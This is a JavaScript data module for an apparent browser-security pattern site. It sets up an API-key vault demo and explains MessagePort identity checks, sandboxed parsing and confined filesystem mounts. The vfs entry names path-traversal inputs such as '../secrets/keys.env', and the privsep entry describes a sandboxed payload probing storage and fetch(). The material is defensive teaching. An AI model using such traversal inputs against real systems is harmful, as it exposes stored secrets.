    blurb: "You shouldn't have to paste an API key or OAuth token into every third-party web app that needs to call a service on your behalf. Keep the secret inside your own vault origin and mint a metered <code>MessagePort</code> for each app — the same architecture powering this site's <a href=\"/ai-router/\">AI router</a> (<code>llmchannel.dev</code>), generalised to any credential. Here Untrusted App receives a 2-call grant port. Vault checks the remaining budget and forwards the key plus prompt to a dedicated Call Worker, returning only the response. Once the second call completes, Vault closes the grant port automatically and the secret never leaves Vault's control.",
    code: `<span class="c">// Vault origin: keep the API key here; hand the app a metered capability port</span>
function mintGrant(limit, callWorkerPort) {
  let remaining = limit;
  const { port1, port2 } = new MessageChannel();
  port1.onmessage = async ({ data: { id, prompt } }) =&gt; {
    if (remaining &lt;= 0) return port1.close();
    remaining--;
    const result = await callUpstream(callWorkerPort, { apiKey: VAULT_SECRET, prompt });
    port1.postMessage({ id, result, remaining });
    if (remaining === 0) port1.close(); <span class="c">// auto-revoke on exhaustion</span>
  };
  return port2; <span class="c">// transfer this to the untrusted app — never VAULT_SECRET</span>
}`,
    tour: {
      steps: [
        ["App asks Vault for a 2-call grant", "Untrusted App requests access. Vault mints a metered channel (limit: 2) and transfers the grant port to App — API_KEY stays inside Vault.", 2600],
        ["Call #1 through the metered port", "App sends prompt #1 down its grant port. Vault decrements remaining from 2 to 1, calls the CSP-locked Call Worker with the secret, and relays only the answer back.", 2600],
        ["Call #2 uses the last credit", "App sends prompt #2. Remaining drops from 1 to 0, Vault relays the final answer, and immediately closes the grant port.", 2600],
        ["Call #3 after quota exhausted", "App tries a third call on the same port. Nothing answers — the grant is closed, and App never saw a single byte of the API key.", 2400],
      ],
    },
    async setup(stage, ui) {
      if (typeof Worker === "undefined") {
        stage.box("no-worker", { html: `<div class="here"><div class="box-title">Workers unavailable</div><p class="small">This browser does not support Dedicated Workers.</p></div>` });
        ui.unsupported("This browser does not support Dedicated Workers.");
        return;
      }

      let alive = true;
      const timers = new Set();
      const later = (fn, ms) => {
        const id = setTimeout(() => { timers.delete(id); if (alive) fn(); }, ms);
        timers.add(id);
        return id;
      };

      const workerUrl = URL.createObjectURL(new Blob([`(${callWorker})()`], { type: "text/javascript" }));
      const worker = new Worker(workerUrl);

      stage.cleanup(() => {
        alive = false;
        timers.forEach(clearTimeout);
        timers.clear();
        worker.terminate();
        URL.revokeObjectURL(workerUrl);
      });

      const appReady = stage.frame("app", {
        title: "Untrusted App", color: "red",
        script: () => {
          let grant = null, pending = null;
          log("holds NO API key — waiting for a grant");
          on("grant", (_, [p]) => {
            grant = p;
            log("received 2-call grant port (still no key)");
            grant.onmessage = ({ data }) => {
              if (pending && pending.id === data.id) {
                clearTimeout(pending.timer);
                pending = null;
              }
              log(`call #${data.id} result: ${data.result}`);
              tell("app-result", { id: data.id, remaining: data.remaining });
            };
            tell("grant-ready");
          });
          on("call", (data) => {
            if (!grant) return log("no grant port yet");
            log(`sending call #${data.id}: "${data.prompt}"`);
            const timer = setTimeout(() => {
              pending = null;
              log("quota exhausted — grant closed (never saw API key)");
              tell("app-timeout", { id: data.id });
            }, 360);
            pending = { id: data.id, timer };
            grant.postMessage({ id: data.id, prompt: data.prompt });
            tell("app-sent", { id: data.id });
          });
        },
      });

      const vaultReady = stage.frame("vault", {
        title: "Your Vault Origin", color: "yellow",
        script: () => {
          const API_KEY = "sk-secret-42";
          let workerPort = null, grantPort = null, remaining = 0;
          const inflight = new Map();
          log(`holding secret: API_KEY = ${API_KEY}`);
          on("worker-port", (_, [p]) => {
            workerPort = p;
            workerPort.onmessage = ({ data }) => {
              const info = inflight.get(data.id);
              inflight.delete(data.id);
              if (!info || !grantPort) return;
              grantPort.postMessage({ id: data.id, result: data.result, remaining: info.leftAfter });
              tell("pulse", { cable: "grant", packet: { color: "yellow", label: `result #${data.id}`, duration: 600 } });
              if (info.leftAfter <= 0) {
                grantPort.close();
                grantPort = null;
                log("quota reached 0 — closed grant port");
                tell("exhausted");
              }
            };
            tell("vault-wired");
          });
          on("mint", (data) => {
            grantPort?.close();
            const ch = new MessageChannel();
            grantPort = ch.port1;
            remaining = data.limit;
            grantPort.onmessage = ({ data: req }) => {
              if (remaining <= 0) {
                grantPort?.close();
                grantPort = null;
                return;
              }
              const before = remaining;
              remaining--;
              inflight.set(req.id, { leftAfter: remaining });
              log(`call #${req.id}: budget ${before} → ${remaining}; delegating to Call Worker`);
              workerPort.postMessage({ id: req.id, apiKey: API_KEY, prompt: req.prompt });
              tell("to-worker", { id: req.id });
            };
            log(`minted ${data.limit}-call grant port (API_KEY stays here)`);
            parent.postMessage({ wire: "minted", limit: data.limit }, "*", [ch.port2]);
          });
        },
      });

      const callerBox = logBox(
        stage,
        "caller",
        "CSP-Locked Call Worker",
        `<p class="small" style="margin:0 0 .35rem">CSP: <code>connect-src api.example.com</code> · Calls: <strong data-calls>0</strong></p>`,
        { kind: "worker", url: "blob:" }
      );
      const callsEl = callerBox.node.querySelector("[data-calls]");
      callerBox.say("dedicated worker idle — accepts calls only from Vault");

      let workerReadyResolve, vaultWiredResolve;
      const workerReady = new Promise((r) => (workerReadyResolve = r));
      const vaultWired = new Promise((r) => (vaultWiredResolve = r));

      worker.onmessage = ({ data }) => {
        if (!alive) return;
        if (data.wire === "worker-ready") workerReadyResolve();
        if (data.wire === "worker-log") callerBox.say(data.text);
        if (data.wire === "worker-done") {
          callsEl.textContent = String(data.count);
          stage.pulse("to-worker", "caller", { color: "teal", label: "result", duration: 600 });
        }
      };

      let call1Btn, call2Btn, call3Btn;

      stage.on(async (name, data, ports) => {
        if (!alive) return;
        if (name === "vault" && data.wire === "vault-wired") vaultWiredResolve();
        if (name === "vault" && data.wire === "minted" && ports[0]) {
          const grantPort = ports[0];
          await stage.transfer("vault", "app", { color: "yellow", label: `grant port (${data.limit})` });
          if (!alive) { grantPort.close(); return; }
          stage.post("app", { cmd: "grant" }, [grantPort]);
          stage.cable("grant", "vault", "app", "yellow", `grant (${data.limit} calls)`);
        }
        if (name === "app" && data.wire === "grant-ready") {
          call1Btn.disabled = false;
        }
        if (name === "app" && data.wire === "app-sent") {
          if (stage.cables.has("grant")) {
            stage.pulse("grant", "app", { color: "yellow", label: `prompt #${data.id}`, duration: 600 });
          }
        }
        if (name === "vault" && data.wire === "to-worker") {
          if (!stage.cables.has("to-worker")) {
            stage.cable("to-worker", "vault", "caller", "teal", "call");
          }
          stage.pulse("to-worker", "vault", { color: "teal", label: "key + prompt", duration: 600 });
        }
        if (name === "app" && data.wire === "app-result") {
          if (data.id === 1) call2Btn.disabled = false;
        }
        if (name === "vault" && data.wire === "exhausted") {
          later(() => {
            stage.cut("grant");
            call3Btn.disabled = false;
          }, isReducedMotion() ? 100 : 560);
        }
      });

      await Promise.all([appReady, vaultReady]);
      if (!alive) return;

      // Wire the Vault iframe directly to the real Dedicated Worker via a MessageChannel.
      const link = new MessageChannel();
      stage.post("vault", { cmd: "worker-port" }, [link.port1]);
      worker.postMessage({ cmd: "vault-port" }, [link.port2]);
      await Promise.all([workerReady, vaultWired]);
      if (!alive) return;

      ui.button("App asks Vault for a 2-call grant", async (btn) => {
        btn.disabled = true;
        await stage.transfer("app", "vault", { color: "ink", label: "request grant" });
        if (!alive) return;
        stage.post("vault", { cmd: "mint", limit: 2 });
      }, false, true);

      call1Btn = ui.button("Call #1 through the metered port", (btn) => {
        btn.disabled = true;
        stage.post("app", { cmd: "call", id: 1, prompt: "Summarise Q3" });
      }, true);

      call2Btn = ui.button("Call #2 uses the last credit", (btn) => {
        btn.disabled = true;
        stage.post("app", { cmd: "call", id: 2, prompt: "Draft changelog" });
      }, true);

      call3Btn = ui.button("Call #3 after quota exhausted", (btn) => {
        btn.disabled = true;
        stage.post("app", { cmd: "call", id: 3, prompt: "Export customer list" });
      }, true);
    },
  },
];

export const securityDeep = {
  "port-identity": {
    how: [
      "When a message arrives over <code>window.postMessage</code>, the browser populates <code>event.origin</code> and <code>event.source</code>, and the sender can't forge them. On a <code>MessagePort</code>, both fields are useless for identity: <code>event.origin</code> is always <code>\"\"</code> and <code>event.source</code> is always <code>null</code>.",
      "That's by design — ports are bearer capabilities. Checking <code>event.origin</code> once during the initial window handshake tells you who you handed the port to, not who still holds it five minutes later. Any holder can transfer its end down another channel to a third party, and your side gets no event when ownership moves.",
      "If you need to know who's at the far end right now, bind the port to a non-extractable ECDSA key pair created with <code>crypto.subtle.generateKey(..., false, [\"sign\", \"verify\"])</code>. Because the private key isn't extractable, even compromised JavaScript in the client can't copy the raw bytes out to another origin.",
      "Whenever you accept a relayed port — or before authorising a sensitive action on a long-lived port — send a fresh 128-bit random nonce and verify the returned signature against the client's known public key. A fresh nonce kills replay attacks; a signature mismatch tells you to call <code>port.close()</code> immediately.",
    ],
    tryIt: [
      "Run Step 2 first and watch Trusted Client's signature verify cleanly even though <code>event.origin</code> logs as <code>\"\"</code>.",
      "Forward the port to Third Party in Step 3, then watch Service challenge the exact same port in Step 4 and slam it shut when Third Party tries to replay the old signature.",
      "Compare this with <a href=\"/patterns/signer/\">keeping signing keys behind a port</a>: even if a key isn't extractable, you must never transfer the private <code>CryptoKey</code> object itself over a port.",
    ],
    uses: [
      "Re-verifying a client after a <code>MessagePort</code> has been passed through a broker, introducer popup, or SharedWorker mesh.",
      "Step-up authentication on a long-lived port before authorising destructive writes, payments, or account changes.",
      "Mutual authentication between two origins whose Service Workers were paired through a third-party hub page.",
    ],
    traps: [
      "Public key distribution still needs a root of trust. In production, fetch the client's public key from its HTTPS origin (or pin it during an origin-checked <code>window.postMessage</code> handshake), rather than trusting whatever key arrives inline on an unverified port.",
      "A single challenge at startup only proves who held the port at that instant. If the client might forward the port later, re-challenge before sensitive operations or sign each critical payload with a per-request nonce.",
      "Web Crypto (<code>crypto.subtle</code>) requires a secure context (HTTPS or <code>localhost</code>), and non-extractable keys can still be cloned if you accidentally pass the <code>CryptoKey</code> itself to <code>postMessage</code> — keep the private key strictly in closure scope or IndexedDB.",
    ],
    related: ["attenuate", "signer", "vault", "swpair"],
  },

  privsep: {
    how: [
      "Desktop and server software learnt this lesson decades ago: OpenSSH splits network parsing into an unprivileged chrooted process, and Chromium parses untrusted JSON, XML and images inside its sandboxed DataDecoder utility process. You can build the exact same privilege separation inside a web app with an <code>&lt;iframe sandbox=\"allow-scripts\"&gt;</code> and a <code>MessagePort</code>.",
      "Omitting <code>allow-same-origin</code> gives the iframe an opaque origin, so it can't read your page's DOM, cookies, <code>localStorage</code> or IndexedDB. Pairing that with a strict CSP (<code>default-src 'none'; connect-src 'none'; img-src 'none'; frame-src 'none'</code>) cuts off every exfiltration channel: even if an attacker achieves full JavaScript execution inside the parser, <code>fetch()</code>, <code>WebSocket</code>, beacons and image tags are all blocked by the browser.",
      "Data moves in and out over one narrow <code>MessagePort</code>. Transferring raw input as an <code>ArrayBuffer</code> hands ownership over zero-copy (the host buffer's <code>byteLength</code> drops to zero), and the host only accepts plain structured data back — never raw HTML injected straight into the DOM.",
      "Because the sandbox is disposable and stateless, you can wrap every parse job in a short watchdog timer. If a catastrophic regex (ReDoS) or infinite loop wedges the parser, call <code>port.close()</code> and <code>iframe.remove()</code>, then spin up a clean replacement.",
    ],
    tryIt: [
      "In Step 2, check the Host app log after parsing clean Markdown: <code>buf.byteLength</code> drops to <code>0</code> the moment the <code>ArrayBuffer</code> is transferred.",
      "In Step 3, watch the hostile payload attempt <code>localStorage</code>, <code>parent.document</code> and <code>fetch()</code> inside the sandbox — all three are blocked while Host's secret stays untouched.",
      "In Step 4, trigger the hung parser and watch the 300ms watchdog destroy the iframe and spawn Parser sandbox #2, then parse clean Markdown again.",
    ],
    uses: [
      "Parsing untrusted user uploads (Markdown, CSV, YAML, EXIF, SVG metadata) before rendering anything in your authenticated app origin.",
      "Sanitising and validating structured tool outputs or code blocks returned by an LLM before acting on them.",
      "Running third-party WebAssembly codecs or document converters with zero network access and hard execution timeouts.",
    ],
    traps: [
      "Don't add <code>allow-same-origin</code> alongside <code>allow-scripts</code> on a sandboxed iframe served from your own origin — that lets the iframe reach up and remove its own <code>sandbox</code> attribute.",
      "A <code>srcdoc</code> iframe with <code>script-src 'unsafe-inline'</code> is handy for self-contained demos, but in production serve the parser from a dedicated static sandbox origin (or with CSP hashes/nonces) so injected script tags inside the sandbox can't run either.",
      "An infinite synchronous loop inside a same-process iframe can still compete for the main thread if the browser doesn't isolate it into its own site process. For guaranteed CPU preemption on heavy untrusted parsing, pair the sandboxed iframe with a Dedicated Worker inside a separate sandbox origin so <code>worker.terminate()</code> kills the thread instantly.",
      "You still need to validate the JSON coming back from the sandbox. A compromised parser can't steal your cookies, but it can return crafted strings if you pass them straight to <code>innerHTML</code>.",
    ],
    related: ["zerocopy", "lend", "vfs", "vault"],
  },

  vfs: {
    how: [
      "Plan 9's best idea was per-process namespaces: a program doesn't get a global filesystem guarded by user IDs — it only sees the directories explicitly mounted into its namespace. WASI preopened directories and <code>vscode.dev</code> webview mounts follow the same principle, and <code>MessagePort</code> brings it straight to browser plugins.",
      "Instead of exposing a global storage bridge where every plugin passes arbitrary paths and hopes the host checks permissions properly, the host mints one <code>MessageChannel</code> per mount. The host's listener on <code>port1</code> closes over two variables — <code>root</code> and <code>mode</code> — and transfers <code>port2</code> to the plugin.",
      "Every path arriving on that port is lexically canonicalised (stripping null bytes, collapsing <code>.</code> and <code>..</code>, and checking the prefix with a trailing slash so <code>/docs-evil</code> can't spoof <code>/docs</code>). Requests outside the subtree get <code>EACCES</code>, writes on a read-only mount get <code>EROFS</code>, and files under <code>/secrets</code> don't even exist from either plugin's point of view.",
      "Revocation is one line: <code>port1.close()</code>. Because each plugin holds its own channel, revoking Drafts Agent's write mount cuts it off immediately while Docs Reader's read-only mount carries on untouched.",
    ],
    tryIt: [
      "Step through both mounts, then watch Docs Reader read <code>/docs/readme.md</code> and get stopped cold on <code>../secrets/keys.env</code> and <code>write /docs/pwn.md</code>.",
      "In Step 4, watch Host's visible file tree gain <code>/drafts/summary.md</code> live when Drafts Agent writes inside its namespace, while <code>/secrets/keys.env</code> still returns <code>EACCES</code>.",
      "In Step 5, revoke Drafts Agent's mount and watch its follow-up write time out with no reply.",
    ],
    uses: [
      "In-browser IDEs and WebContainer-style workspaces mounting specific project folders into untrusted language servers or AI coding agents.",
      "Plugin ecosystems where a summariser gets read-only access to <code>/docs</code> and an exporter gets write-only access to <code>/out</code>.",
      "Wrapping the Origin Private File System (OPFS) or File System Access handles behind a strict policy port for sandboxed widgets.",
    ],
    traps: [
      "Never use a naive <code>path.startsWith(root)</code> check without canonicalising <code>..</code> segments and checking for a trailing <code>/</code> (or exact equality) — otherwise <code>/docs/../secrets</code> or <code>/docs2/foo</code> slips right past.",
      "If your backing store supports symlinks (or maps to real disk via the File System Access API), lexical path checks aren't enough: walk directory handles segment by segment with <code>getDirectoryHandle()</code> rather than joining strings.",
      "Closing the host port doesn't fire a close event in the plugin. Always put timeouts on filesystem RPCs so a revoked plugin fails cleanly instead of hanging.",
      "A port is still a bearer token: if Drafts Agent forwards its <code>/drafts</code> port to another frame, that frame inherits write access to <code>/drafts</code> until you close the host end.",
    ],
    related: ["attenuate", "privsep", "mounted", "vault"],
  },

  vault: {
    how: [
      "Today's web trains users to copy raw API keys and OAuth tokens into random client-side apps. Once you paste a key into a site's input box, that origin can read it, exfiltrate it, or keep burning your credit long after you close the tab. This site's <a href=\"/ai-router/\">AI router</a> (<code>llmchannel.dev</code>) flips that model around using a capability vault, and the exact same pattern works for any secret.",
      "The secret stays inside one origin you trust — Your Vault Origin — stored in its own origin-scoped storage. When an untrusted app wants to make API calls, it asks the vault for a grant. You pick the scope and call budget, and the vault mints a fresh <code>MessageChannel</code>, keeps <code>port1</code> wrapped in a quota counter, and transfers <code>port2</code> to the app.",
      "When the app posts a prompt down its grant port, Vault checks the remaining credits, decrements the counter, and delegates the actual network call to a dedicated Call Worker whose CSP restricts <code>connect-src</code> to the specific upstream API endpoint. Only the sanitised response goes back across the grant port to the app.",
      "When the quota hits zero — or when you hit revoke — Vault calls <code>port1.close()</code>. The app never held the key, can't mint another call, and doesn't need to be trusted to clean up after itself.",
    ],
    tryIt: [
      "Step through the grant request and watch <code>grant port (2)</code> fly from Vault to Untrusted App while <code>API_KEY = sk-secret-42</code> stays put.",
      "Run Call #1 and Call #2 and watch the teal Call Worker handle both requests on a real Worker thread before Vault automatically cuts the yellow grant cable at zero credits.",
      "Run Call #3 after exhaustion: Untrusted App's request goes nowhere, and neither Vault nor the Call Worker even sees it.",
    ],
    uses: [
      "Bring-your-own-key AI apps like <a href=\"/ai-router/\">Port Authority's AI router</a> (<code>llmchannel.dev</code>), letting static web apps call your LLM provider without ever seeing your key.",
      "OAuth and webhook brokers that hand untrusted widgets a 5-call or 10-minute capability port instead of a broad bearer token.",
      "Payment, email or cloud-storage powerboxes (in the spirit of Sandstorm Powerbox) where the user authorises one scoped action per channel.",
    ],
    traps: [
      "The vault origin must enforce a tight CSP on its Call Worker (for example, <code>connect-src https://api.openai.com</code>) and never let the untrusted app choose arbitrary request URLs or dump raw request headers back in error messages — otherwise the app can bounce the secret to an attacker-controlled server.",
      "Rate-limit and inspect request payloads inside the vault before attaching credentials. A metered 2-call port still lets an app send a huge payload on those 2 calls unless you also cap tokens, bytes or allowed endpoints.",
      "In cross-site iframes, storage partitioning means a hidden vault iframe won't always see the same IndexedDB keys as your top-level vault tab. Use a top-level popup opened via <code>window.open()</code> (as <a href=\"/ai-router/\">AI router</a> does) so the vault runs in its own unpartitioned first-party origin.",
      "Remember that closing the grant port is silent on the app's side, and any secret that's returned verbatim inside an upstream API error string could still leak unless Vault scrubs errors before forwarding.",
    ],
    related: ["signer", "port-identity", "attenuate", "privsep"],
  },
};

export const securityUsage = {
  "port-identity": {
    code: `<span class="c">// A broker popup handed our service a port that claims to be the billing app.</span>
<span class="c">// Because event.origin on port messages is always "", verify before trusting it.</span>
async function verifyHolder(port, expectedPublicKey) {
  const nonce = crypto.getRandomValues(new Uint8Array(16));
  const reply = new Promise((resolve) =&gt; {
    const timer = setTimeout(() =&gt; resolve(null), 1500);
    port.addEventListener("message", (e) =&gt; {
      clearTimeout(timer);
      resolve(e.data?.sig || null);
    }, { once: true });
    port.start();
  });
  port.postMessage({ type: "challenge", nonce });
  const sig = await reply;
  const ok = Boolean(sig) &amp;&amp; await crypto.subtle.verify(
    { name: "ECDSA", hash: "SHA-256" }, expectedPublicKey, sig, nonce
  );
  if (!ok) port.close();
  return ok;
}`,
    when: "A service receives a <code>MessagePort</code> forwarded through an introducer popup or SharedWorker hub and needs to know the real client still holds the far end before executing a privileged action. Because <code>MessageEvent.origin</code> is always empty on ports and any holder can silently forward a port onward, challenging the port with a fresh nonce against a non-extractable ECDSA key proves current possession rather than just who opened the original channel.",
  },

  privsep: {
    code: `<span class="c">// Host app: isolate untrusted Markdown/YAML parsing in a throwaway zero-network frame</span>
async function parseUntrusted(rawText, timeoutMs = 300) {
  const { frame, port } = await getOrSpawnParserSandbox();
  const bytes = new TextEncoder().encode(rawText);
  return new Promise((resolve, reject) =&gt; {
    const timer = setTimeout(() =&gt; {
      port.close();
      frame.remove();             <span class="c">// kill wedged sandbox on timeout</span>
      reject(new Error("parser timed out"));
    }, timeoutMs);
    port.onmessage = ({ data }) =&gt; { clearTimeout(timer); resolve(data.ast); };
    port.postMessage({ buf: bytes.buffer }, [bytes.buffer]); <span class="c">// zero-copy transfer</span>
  });
}`,
    when: "An authenticated web app accepts user-uploaded documents, third-party templates or raw LLM output and needs to parse them without exposing session cookies, storage or the DOM to a parser vulnerability. Running the parser inside an opaque-origin <code>&lt;iframe sandbox=\"allow-scripts\"&gt;</code> with CSP <code>default-src 'none'</code> gives you browser-enforced zero-network isolation and instant teardown if a malicious payload hangs.",
  },

  vfs: {
    code: `<span class="c">// Host workspace: mount a read-only /docs port for one plugin and /drafts (rw) for another</span>
const docsMount = createVfsMount(workspaceFiles, "/docs", "ro");
const draftsMount = createVfsMount(workspaceFiles, "/drafts", "rw");

docsPlugin.contentWindow.postMessage({ mount: "/docs" }, docsOrigin, [docsMount.port]);
draftsAgent.contentWindow.postMessage({ mount: "/drafts" }, agentOrigin, [draftsMount.port]);

<span class="c">// Later, when the user disables the AI agent or switches branches:</span>
draftsMount.revoke(); <span class="c">// closes host port; Docs Reader's /docs mount keeps working</span>`,
    when: "A browser-based IDE, note editor or agent host runs multiple third-party plugins against a shared workspace and wants least-privilege file access without maintaining a brittle central ACL table. Minting one confined <code>MessagePort</code> per subtree means each plugin literally can't name files outside its mount, and revoking one plugin's access is a single <code>port.close()</code>.",
  },

  vault: {
    code: `<span class="c">// Third-party web app: ask the user's vault popup for a metered API capability</span>
const popup = window.open("https://vault.example/grant", "", "popup");
const grantPort = await waitForGrantPort(popup, "https://vault.example");

<span class="c">// Send prompts over the port; the app never touches the user's API key</span>
grantPort.onmessage = ({ data }) =&gt; renderAnswer(data.result);
grantPort.postMessage({ id: 1, prompt: "Summarise these release notes" });

<span class="c">// Inside vault.example, the grant handler checks remaining credits, calls its</span>
<span class="c">// CSP-locked Call Worker with the stored key, and closes the port at zero.</span>`,
    when: "A client-side app wants to call an authenticated API — an LLM provider, email service or cloud backend — using the user's own account without ever asking the user to paste their secret key into the app. Keeping credentials inside a dedicated vault origin (like <a href=\"/ai-router/\">Port Authority's AI router</a>) and lending out metered, revocable <code>MessagePort</code> grants bounds both blast radius and spend.",
  },
};
